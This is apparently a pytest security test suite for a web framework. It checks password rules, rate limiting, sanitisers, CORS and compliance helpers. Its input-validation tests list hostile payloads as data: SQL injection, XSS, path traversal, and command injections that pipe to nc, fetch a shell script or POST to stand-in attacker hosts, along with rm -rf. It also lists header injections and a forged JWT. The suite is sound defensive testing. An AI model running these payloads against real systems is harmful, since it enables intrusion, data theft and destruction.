"""Security vulnerability tests for Connect by Snash framework."""

import pytest
import json
import time
import hashlib
import secrets
from unittest.mock import Mock, patch, MagicMock
from datetime import datetime, timedelta

from backend.core.security import SecurityManager
from backend.services.user_service import UserService
from backend.api.auth_api import auth_bp
from backend.api.workflow_api import workflow_bp


@pytest.mark.security
class TestAuthenticationSecurity:
    """Test authentication security mechanisms."""
    
    @pytest.fixture
    def security_manager(self, test_config):
        """Create security manager for testing."""
        return SecurityManager(test_config)
    
    @pytest.fixture
    def user_service(self, database_manager, security_manager):
        """Create user service for testing."""
        return UserService(database_manager, security_manager)
    
    def test_password_strength_requirements(self, security_manager):
        """Test password strength validation."""
        weak_passwords = [
            'password',
            '123456',
            'qwerty',
            'abc123',
            'password123',
            'admin',
            'user',
            '12345678',
            'Password',  # No special chars or numbers
            'password1',  # No special chars
            'Password!',  # Too short
        ]
        
        strong_passwords = [
            'MySecureP@ssw0rd!',
            'C0mpl3x_P@ssw0rd',
            'Str0ng!P@ssw0rd123',
            'S3cur3_Syst3m!2024',
            'MyL0ng&C0mpl3xP@ssw0rd'
        ]
        
        # Test weak passwords are rejected
        for weak_password in weak_passwords:
            is_strong = security_manager.validate_password_strength(weak_password)
            assert not is_strong, f"Weak password '{weak_password}' was accepted"
        
        # Test strong passwords are accepted
        for strong_password in strong_passwords:
            is_strong = security_manager.validate_password_strength(strong_password)
            assert is_strong, f"Strong password '{strong_password}' was rejected"
    
    def test_brute_force_protection(self, security_manager):
        """Test brute force attack protection."""
        user_id = 'test-user-123'
        max_attempts = 5
        
        # Simulate failed login attempts
        for attempt in range(max_attempts):
            result = security_manager.check_rate_limit(f'login:{user_id}', max_attempts, 300)
            assert result, f"Rate limit triggered too early at attempt {attempt + 1}"
        
        # Next attempt should be blocked
        result = security_manager.check_rate_limit(f'login:{user_id}', max_attempts, 300)
        assert not result, "Brute force protection failed - should be blocked"
        
        # Test lockout duration
        time.sleep(1)  # Brief wait
        result = security_manager.check_rate_limit(f'login:{user_id}', max_attempts, 300)
        assert not result, "Account should still be locked"
    
    def test_session_security(self, security_manager, mock_user):
        """Test session security mechanisms."""
        # Generate session token
        session_token = security_manager.generate_session_token(mock_user['id'])
        assert session_token is not None
        assert len(session_token) >= 32  # Minimum token length
        
        # Validate session token
        is_valid = security_manager.validate_session_token(session_token, mock_user['id'])
        assert is_valid
        
        # Test session token uniqueness
        token2 = security_manager.generate_session_token(mock_user['id'])
        assert token2 != session_token, "Session tokens should be unique"
        
        # Test invalid session token
        invalid_token = 'invalid-token-123'
        is_valid = security_manager.validate_session_token(invalid_token, mock_user['id'])
        assert not is_valid
    
    def test_jwt_token_security(self, security_manager, mock_user):
        """Test JWT token security."""
        # Generate JWT token
        token = security_manager.generate_jwt_token(mock_user)
        assert token is not None
        
        # Validate token
        payload = security_manager.validate_jwt_token(token)
        assert payload is not None
        assert payload['user_id'] == mock_user['id']
        
        # Test token tampering
        tampered_token = token[:-5] + 'XXXXX'  # Modify token
        payload = security_manager.validate_jwt_token(tampered_token)
        assert payload is None, "Tampered token should be invalid"
        
        # Test expired token
        with patch('time.time', return_value=time.time() + 7200):  # 2 hours later
            payload = security_manager.validate_jwt_token(token)
            assert payload is None, "Expired token should be invalid"
    
    def test_multi_factor_authentication(self, security_manager, mock_user):
        """Test multi-factor authentication."""
        # Generate MFA secret
        mfa_secret = security_manager.generate_mfa_secret()
        assert mfa_secret is not None
        assert len(mfa_secret) >= 16
        
        # Generate TOTP code
        totp_code = security_manager.generate_totp_code(mfa_secret)
        assert totp_code is not None
        assert len(totp_code) == 6
        assert totp_code.isdigit()
        
        # Validate TOTP code
        is_valid = security_manager.validate_totp_code(mfa_secret, totp_code)
        assert is_valid
        
        # Test invalid TOTP code
        invalid_code = '000000'
        is_valid = security_manager.validate_totp_code(mfa_secret, invalid_code)
        assert not is_valid
    
    def test_account_lockout_mechanisms(self, user_service, mock_user):
        """Test account lockout after suspicious activity."""
        user_id = mock_user['id']
        
        with patch.object(user_service, 'get_user') as mock_get:
            mock_get.return_value = mock_user
            
            with patch.object(user_service, 'update_user') as mock_update:
                # Simulate suspicious activity
                user_service.record_failed_login(user_id)
                user_service.record_failed_login(user_id)
                user_service.record_failed_login(user_id)
                user_service.record_failed_login(user_id)
                user_service.record_failed_login(user_id)  # 5th attempt
                
                # Account should be locked
                is_locked = user_service.is_account_locked(user_id)
                assert is_locked, "Account should be locked after multiple failed attempts"
                
                # Verify update was called to lock account
                mock_update.assert_called()


@pytest.mark.security
class TestInputValidationSecurity:
    """Test input validation and sanitization."""
    
    @pytest.fixture
    def security_manager(self, test_config):
        """Create security manager for testing."""
        return SecurityManager(test_config)
    
    def test_sql_injection_prevention(self, security_manager):
        """Test SQL injection attack prevention."""
        malicious_inputs = [
            "'; DROP TABLE users; --",
            "' OR '1'='1",
            "'; DELETE FROM users WHERE '1'='1'; --",
            "' UNION SELECT * FROM users --",
            "'; INSERT INTO users (username) VALUES ('hacker'); --",
            "' OR 1=1 --",
            "'; EXEC xp_cmdshell('dir'); --"
        ]
        
        for malicious_input in malicious_inputs:
            sanitized = security_manager.sanitize_input(malicious_input)
            
            # Should not contain SQL keywords
            assert 'DROP' not in sanitized.upper()
            assert 'DELETE' not in sanitized.upper()
            assert 'INSERT' not in sanitized.upper()
            assert 'UNION' not in sanitized.upper()
            assert 'EXEC' not in sanitized.upper()
            assert '--' not in sanitized
            assert "'" not in sanitized or sanitized.count("'") % 2 == 0
    
    def test_xss_prevention(self, security_manager):
        """Test Cross-Site Scripting (XSS) prevention."""
        xss_payloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
            'javascript:alert("XSS")',
            '<iframe src="javascript:alert(\'XSS\');"></iframe>',
            '<body onload=alert("XSS")>',
            '<div onclick="alert(\'XSS\')">Click me</div>',
            '<a href="javascript:alert(\'XSS\')">Link</a>'
        ]
        
        for xss_payload in xss_payloads:
            sanitized = security_manager.sanitize_html_input(xss_payload)
            
            # Should not contain script tags or event handlers
            assert '<script' not in sanitized.lower()
            assert 'javascript:' not in sanitized.lower()
            assert 'onload=' not in sanitized.lower()
            assert 'onerror=' not in sanitized.lower()
            assert 'onclick=' not in sanitized.lower()
            assert 'alert(' not in sanitized.lower()
    
    def test_command_injection_prevention(self, security_manager):
        """Test command injection prevention."""
        command_injections = [
            'test; rm -rf /',
            'test && cat /etc/passwd',
            'test | nc attacker.com 4444',
            'test; wget http://malicious.com/shell.sh',
            'test`whoami`',
            'test$(id)',
            'test; curl -X POST http://evil.com/data',
            'test; python -c "import os; os.system(\'rm -rf /\')"'
        ]
        
        for injection in command_injections:
            sanitized = security_manager.sanitize_command_input(injection)
            
            # Should not contain command separators or dangerous commands
            assert ';' not in sanitized
            assert '&&' not in sanitized
            assert '||' not in sanitized
            assert '|' not in sanitized
            assert '`' not in sanitized
            assert '$(' not in sanitized
            assert 'rm ' not in sanitized.lower()
            assert 'wget ' not in sanitized.lower()
            assert 'curl ' not in sanitized.lower()
    
    def test_path_traversal_prevention(self, security_manager):
        """Test path traversal attack prevention."""
        path_traversals = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\system32\\config\\sam',
            '/etc/passwd',
            'C:\\Windows\\System32\\config\\SAM',
            '....//....//....//etc/passwd',
            '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',  # URL encoded
            '..%252f..%252f..%252fetc%252fpasswd',  # Double URL encoded
            '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd'  # Unicode encoded
        ]
        
        for path_traversal in path_traversals:
            sanitized = security_manager.sanitize_file_path(path_traversal)
            
            # Should not contain path traversal sequences
            assert '../' not in sanitized
            assert '..\\' not in sanitized
            assert not sanitized.startswith('/')
            assert not sanitized.startswith('C:\\')
            assert 'etc/passwd' not in sanitized.lower()
            assert 'system32' not in sanitized.lower()
    
    def test_ldap_injection_prevention(self, security_manager):
        """Test LDAP injection prevention."""
        ldap_injections = [
            '*)(uid=*))(|(uid=*',
            '*)(|(password=*))',
            '*)(&(objectClass=user)(uid=admin))',
            '*))%00',
            '*()|%26',
            '*)(objectClass=*',
            '*)((|userPassword=*)'
        ]
        
        for injection in ldap_injections:
            sanitized = security_manager.sanitize_ldap_input(injection)
            
            # Should escape LDAP special characters
            assert '*)(' not in sanitized
            assert '|(uid=' not in sanitized
            assert '&(' not in sanitized
            assert '%00' not in sanitized
            assert '%26' not in sanitized
    
    def test_email_validation_security(self, security_manager):
        """Test email validation security."""
        malicious_emails = [
            'test@example.com<script>alert("XSS")</script>',
            'test+<script>@example.com',
            'test@example.com\r\nBcc: attacker@evil.com',
            'test@example.com\nSubject: Spam',
            'test@[127.0.0.1]',  # IP address in brackets
            'test@localhost',
            'test@192.168.1.1',
            '"test\"@example.com',
            'test@example..com',  # Double dot
            'test@.example.com'   # Leading dot
        ]
        
        valid_emails = [
            'user@example.com',
            'test.email@domain.co.uk',
            'user+tag@example.org',
            'firstname.lastname@company.com'
        ]
        
        # Test malicious emails are rejected
        for email in malicious_emails:
            is_valid = security_manager.validate_email(email)
            assert not is_valid, f"Malicious email '{email}' was accepted"
        
        # Test valid emails are accepted
        for email in valid_emails:
            is_valid = security_manager.validate_email(email)
            assert is_valid, f"Valid email '{email}' was rejected"


@pytest.mark.security
class TestEncryptionSecurity:
    """Test encryption and cryptographic security."""
    
    @pytest.fixture
    def security_manager(self, test_config):
        """Create security manager for testing."""
        return SecurityManager(test_config)
    
    def test_data_encryption_strength(self, security_manager):
        """Test data encryption strength and randomness."""
        test_data = 'Sensitive information that needs encryption'
        
        # Encrypt data multiple times
        encrypted_values = []
        for _ in range(10):
            encrypted = security_manager.encrypt_data(test_data)
            encrypted_values.append(encrypted)
            
            # Verify encryption worked
            assert encrypted != test_data
            assert len(encrypted) > len(test_data)  # Should be longer due to padding/encoding
            
            # Verify decryption works
            decrypted = security_manager.decrypt_data(encrypted)
            assert decrypted == test_data
        
        # All encrypted values should be different (due to random IV/salt)
        assert len(set(encrypted_values)) == len(encrypted_values), "Encrypted values should be unique"
    
    def test_key_derivation_security(self, security_manager):
        """Test key derivation function security."""
        password = 'TestPassword123!'
        
        # Generate multiple keys from same password
        keys = []
        for _ in range(5):
            key = security_manager.derive_key(password)
            keys.append(key)
            
            # Key should be of appropriate length
            assert len(key) >= 32  # At least 256 bits
        
        # All keys should be different due to random salt
        assert len(set(keys)) == len(keys), "Derived keys should be unique"
    
    def test_secure_random_generation(self, security_manager):
        """Test secure random number generation."""
        # Generate multiple random values
        random_values = []
        for _ in range(100):
            random_value = security_manager.generate_secure_random(32)
            random_values.append(random_value)
            
            # Should be of correct length
            assert len(random_value) == 32
        
        # All values should be unique
        assert len(set(random_values)) == len(random_values), "Random values should be unique"
        
        # Test randomness quality (basic statistical test)
        combined = b''.join(random_values)
        byte_counts = [0] * 256
        
        for byte_val in combined:
            byte_counts[byte_val] += 1
        
        # Check for reasonable distribution (not perfect, but should be decent)
        min_count = min(byte_counts)
        max_count = max(byte_counts)
        ratio = max_count / min_count if min_count > 0 else float('inf')
        
        # Ratio should not be too high (indicating poor randomness)
        assert ratio < 10, f"Poor randomness detected: ratio {ratio}"
    
    def test_hash_function_security(self, security_manager):
        """Test cryptographic hash function security."""
        test_data = 'Data to be hashed'
        
        # Generate hash
        hash_value = security_manager.hash_data(test_data)
        assert hash_value is not None
        assert len(hash_value) >= 32  # At least 256 bits
        
        # Same input should produce same hash
        hash_value2 = security_manager.hash_data(test_data)
        assert hash_value == hash_value2
        
        # Different input should produce different hash
        different_data = 'Different data to be hashed'
        different_hash = security_manager.hash_data(different_data)
        assert different_hash != hash_value
        
        # Small change should produce completely different hash (avalanche effect)
        similar_data = 'Data to be hashed!'
        similar_hash = security_manager.hash_data(similar_data)
        assert similar_hash != hash_value
        
        # Calculate Hamming distance to verify avalanche effect
        def hamming_distance(h1, h2):
            return sum(c1 != c2 for c1, c2 in zip(h1, h2))
        
        distance = hamming_distance(hash_value, similar_hash)
        # Should have significant difference (at least 25% of bits different)
        assert distance > len(hash_value) * 0.25


@pytest.mark.security
class TestAPISecurityVulnerabilities:
    """Test API security vulnerabilities."""
    
    def test_rate_limiting_protection(self, client):
        """Test API rate limiting protection."""
        # Make rapid requests to trigger rate limiting
        responses = []
        for _ in range(100):  # Exceed rate limit
            response = client.get('/api/health')
            responses.append(response.status_code)
        
        # Should eventually get rate limited (429 status)
        rate_limited_responses = [r for r in responses if r == 429]
        assert len(rate_limited_responses) > 0, "Rate limiting should be triggered"
    
    def test_cors_security(self, client):
        """Test CORS security configuration."""
        # Test preflight request
        response = client.options('/api/auth/login', headers={
            'Origin': 'https://malicious-site.com',
            'Access-Control-Request-Method': 'POST',
            'Access-Control-Request-Headers': 'Content-Type'
        })
        
        # Should not allow arbitrary origins
        cors_origin = response.headers.get('Access-Control-Allow-Origin')
        assert cors_origin != '*', "CORS should not allow all origins"
        assert cors_origin != 'https://malicious-site.com', "CORS should not allow malicious origins"
    
    def test_content_type_validation(self, client):
        """Test content type validation."""
        # Test with invalid content type
        response = client.post('/api/auth/login', 
                             data='malicious data',
                             content_type='text/plain')
        
        # Should reject non-JSON content for JSON endpoints
        assert response.status_code in [400, 415], "Should reject invalid content type"
    
    def test_request_size_limits(self, client):
        """Test request size limits."""
        # Create oversized payload
        large_payload = {'data': 'x' * 1000000}  # 1MB of data
        
        response = client.post('/api/workflows',
                             json=large_payload,
                             headers={'Authorization': 'Bearer fake-token'})
        
        # Should reject oversized requests
        assert response.status_code in [413, 400], "Should reject oversized requests"
    
    def test_header_injection_protection(self, client):
        """Test HTTP header injection protection."""
        malicious_headers = {
            'X-Forwarded-For': '127.0.0.1\r\nX-Injected-Header: malicious',
            'User-Agent': 'Mozilla/5.0\r\nX-Injected: attack',
            'Referer': 'https://example.com\r\nSet-Cookie: malicious=true'
        }
        
        response = client.get('/api/health', headers=malicious_headers)
        
        # Response should not contain injected headers
        response_headers = dict(response.headers)
        assert 'X-Injected-Header' not in response_headers
        assert 'X-Injected' not in response_headers
        assert 'Set-Cookie' not in response_headers or 'malicious=true' not in response_headers.get('Set-Cookie', '')
    
    def test_authentication_bypass_attempts(self, client):
        """Test authentication bypass attempts."""
        bypass_attempts = [
            {'Authorization': 'Bearer null'},
            {'Authorization': 'Bearer undefined'},
            {'Authorization': 'Bearer '},
            {'Authorization': 'Basic YWRtaW46YWRtaW4='},  # admin:admin
            {'Authorization': 'Bearer eyJhbGciOiJub25lIn0.eyJ1c2VyX2lkIjoiYWRtaW4ifQ.'},  # None algorithm
            {'X-User-Id': 'admin'},  # Direct user ID injection
            {'X-Admin': 'true'},
        ]
        
        for headers in bypass_attempts:
            response = client.get('/api/workflows', headers=headers)
            
            # Should require proper authentication
            assert response.status_code in [401, 403], f"Authentication bypass with headers: {headers}"
    
    def test_privilege_escalation_protection(self, client, mock_user_token):
        """Test privilege escalation protection."""
        # Try to access admin endpoints with regular user token
        admin_endpoints = [
            '/api/admin/users',
            '/api/admin/system',
            '/api/admin/logs',
            '/api/admin/config'
        ]
        
        headers = {'Authorization': f'Bearer {mock_user_token}'}
        
        for endpoint in admin_endpoints:
            response = client.get(endpoint, headers=headers)
            
            # Should deny access to admin endpoints
            assert response.status_code in [403, 404], f"Privilege escalation possible at {endpoint}"


@pytest.mark.security
class TestDataProtectionSecurity:
    """Test data protection and privacy security."""
    
    @pytest.fixture
    def security_manager(self, test_config):
        """Create security manager for testing."""
        return SecurityManager(test_config)
    
    def test_sensitive_data_masking(self, security_manager):
        """Test sensitive data masking in logs and responses."""
        sensitive_data = {
            'password': 'MySecretPassword123!',
            'credit_card': '4532-1234-5678-9012',
            'ssn': '123-45-6789',
            'api_key': 'sk_live_1234567890abcdef',
            'email': 'user@example.com',
            'phone': '+1-555-123-4567'
        }
        
        masked_data = security_manager.mask_sensitive_data(sensitive_data)
        
        # Passwords should be completely masked
        assert masked_data['password'] == '***MASKED***'
        
        # Credit cards should show only last 4 digits
        assert masked_data['credit_card'].endswith('9012')
        assert '*' in masked_data['credit_card']
        
        # SSN should be partially masked
        assert masked_data['ssn'].endswith('6789')
        assert '*' in masked_data['ssn']
        
        # API keys should be masked
        assert 'sk_live_' not in masked_data['api_key'] or '***' in masked_data['api_key']
        
        # Email should be partially masked
        assert '@example.com' in masked_data['email']
        assert '*' in masked_data['email']
    
    def test_pii_detection_and_protection(self, security_manager):
        """Test PII detection and protection."""
        text_with_pii = """
        User John Doe (SSN: 123-45-6789) has email john.doe@example.com
        and phone number +1-555-123-4567. His credit card is 4532-1234-5678-9012.
        """
        
        # Detect PII
        pii_detected = security_manager.detect_pii(text_with_pii)
        assert pii_detected, "PII should be detected in text"
        
        # Redact PII
        redacted_text = security_manager.redact_pii(text_with_pii)
        
        # Should not contain original PII
        assert '123-45-6789' not in redacted_text
        assert 'john.doe@example.com' not in redacted_text
        assert '+1-555-123-4567' not in redacted_text
        assert '4532-1234-5678-9012' not in redacted_text
        
        # Should contain redaction markers
        assert '[REDACTED]' in redacted_text or '***' in redacted_text
    
    def test_data_retention_compliance(self, security_manager):
        """Test data retention compliance."""
        # Test data age calculation
        old_timestamp = datetime.now() - timedelta(days=400)  # Over 1 year old
        recent_timestamp = datetime.now() - timedelta(days=30)  # Recent
        
        # Check if data should be purged based on retention policy
        should_purge_old = security_manager.should_purge_data(old_timestamp, retention_days=365)
        should_purge_recent = security_manager.should_purge_data(recent_timestamp, retention_days=365)
        
        assert should_purge_old, "Old data should be marked for purging"
        assert not should_purge_recent, "Recent data should not be marked for purging"
    
    def test_secure_data_deletion(self, security_manager):
        """Test secure data deletion."""
        # Create test data
        test_data = 'Sensitive data that needs secure deletion'
        
        # Simulate secure deletion
        deletion_result = security_manager.secure_delete_data(test_data)
        
        assert deletion_result['success'], "Secure deletion should succeed"
        assert deletion_result['overwrite_passes'] >= 3, "Should perform multiple overwrite passes"
        assert deletion_result['verification_passed'], "Deletion verification should pass"
    
    def test_audit_trail_integrity(self, security_manager):
        """Test audit trail integrity and tamper detection."""
        # Create audit log entry
        audit_entry = {
            'timestamp': datetime.now().isoformat(),
            'user_id': 'user-123',
            'action': 'login',
            'resource': '/api/auth/login',
            'ip_address': '192.168.1.100',
            'user_agent': 'Mozilla/5.0...'
        }
        
        # Generate integrity hash
        integrity_hash = security_manager.generate_audit_hash(audit_entry)
        assert integrity_hash is not None
        assert len(integrity_hash) >= 32
        
        # Verify integrity
        is_valid = security_manager.verify_audit_integrity(audit_entry, integrity_hash)
        assert is_valid, "Audit entry integrity should be valid"
        
        # Test tamper detection
        tampered_entry = audit_entry.copy()
        tampered_entry['action'] = 'admin_access'  # Modify entry
        
        is_valid_tampered = security_manager.verify_audit_integrity(tampered_entry, integrity_hash)
        assert not is_valid_tampered, "Tampered audit entry should be detected"


@pytest.mark.security
class TestComplianceSecurity:
    """Test compliance and regulatory security requirements."""
    
    @pytest.fixture
    def security_manager(self, test_config):
        """Create security manager for testing."""
        return SecurityManager(test_config)
    
    def test_gdpr_compliance(self, security_manager):
        """Test GDPR compliance features."""
        user_data = {
            'id': 'user-123',
            'email': 'user@example.com',
            'name': 'John Doe',
            'preferences': {'newsletter': True},
            'created_at': datetime.now().isoformat()
        }
        
        # Test right to access (data export)
        exported_data = security_manager.export_user_data(user_data['id'])
        assert exported_data is not None
        assert 'personal_data' in exported_data
        assert 'processing_activities' in exported_data
        
        # Test right to rectification (data correction)
        correction_result = security_manager.correct_user_data(
            user_data['id'], 
            {'email': 'newemail@example.com'}
        )
        assert correction_result['success']
        
        # Test right to erasure (right to be forgotten)
        erasure_result = security_manager.erase_user_data(user_data['id'])
        assert erasure_result['success']
        assert erasure_result['data_removed'] > 0
        
        # Test data portability
        portable_data = security_manager.export_portable_data(user_data['id'])
        assert portable_data is not None
        assert 'format' in portable_data
        assert portable_data['format'] in ['json', 'csv', 'xml']
    
    def test_hipaa_compliance(self, security_manager):
        """Test HIPAA compliance features."""
        # Test PHI (Protected Health Information) handling
        phi_data = {
            'patient_id': 'P123456',
            'medical_record': 'Confidential medical information',
            'diagnosis': 'Test diagnosis',
            'treatment': 'Test treatment'
        }
        
        # PHI should be encrypted at rest
        encrypted_phi = security_manager.encrypt_phi(phi_data)
        assert encrypted_phi != phi_data
        
        # PHI access should be logged
        access_log = security_manager.log_phi_access(
            user_id='doctor-123',
            patient_id=phi_data['patient_id'],
            access_type='read'
        )
        assert access_log['logged']
        assert access_log['audit_id'] is not None
        
        # Test minimum necessary access
        limited_phi = security_manager.apply_minimum_necessary(
            phi_data, 
            user_role='nurse',
            purpose='medication_administration'
        )
        assert 'patient_id' in limited_phi
        assert 'treatment' in limited_phi
        # Diagnosis might be excluded for nurses
    
    def test_pci_dss_compliance(self, security_manager):
        """Test PCI DSS compliance features."""
        # Test credit card data handling
        card_data = {
            'card_number': '4532123456789012',
            'expiry_date': '12/25',
            'cvv': '123',
            'cardholder_name': 'John Doe'
        }
        
        # Card data should be tokenized, not stored
        token = security_manager.tokenize_card_data(card_data)
        assert token != card_data['card_number']
        assert len(token) >= 16
        
        # Original card data should not be stored
        stored_data = security_manager.get_stored_card_data(token)
        assert 'card_number' not in stored_data or stored_data['card_number'].startswith('****')
        
        # Test PCI DSS network security
        network_security = security_manager.validate_pci_network_security()
        assert network_security['firewall_configured']
        assert network_security['default_passwords_changed']
        assert network_security['data_transmission_encrypted']
    
    def test_sox_compliance(self, security_manager):
        """Test SOX compliance features."""
        # Test financial data controls
        financial_transaction = {
            'transaction_id': 'TXN123456',
            'amount': 1000.00,
            'account_from': 'ACC001',
            'account_to': 'ACC002',
            'timestamp': datetime.now().isoformat()
        }
        
        # Financial transactions should have digital signatures
        signature = security_manager.sign_financial_transaction(financial_transaction)
        assert signature is not None
        
        # Verify signature
        is_valid = security_manager.verify_financial_signature(financial_transaction, signature)
        assert is_valid
        
        # Test segregation of duties
        approval_required = security_manager.requires_approval(
            transaction_amount=financial_transaction['amount'],
            user_role='accountant'
        )
        assert approval_required  # Large transactions should require approval
        
        # Test audit trail for financial data
        audit_trail = security_manager.create_financial_audit_trail(financial_transaction)
        assert audit_trail['immutable']
        assert audit_trail['timestamp_verified']
        assert audit_trail['user_authenticated']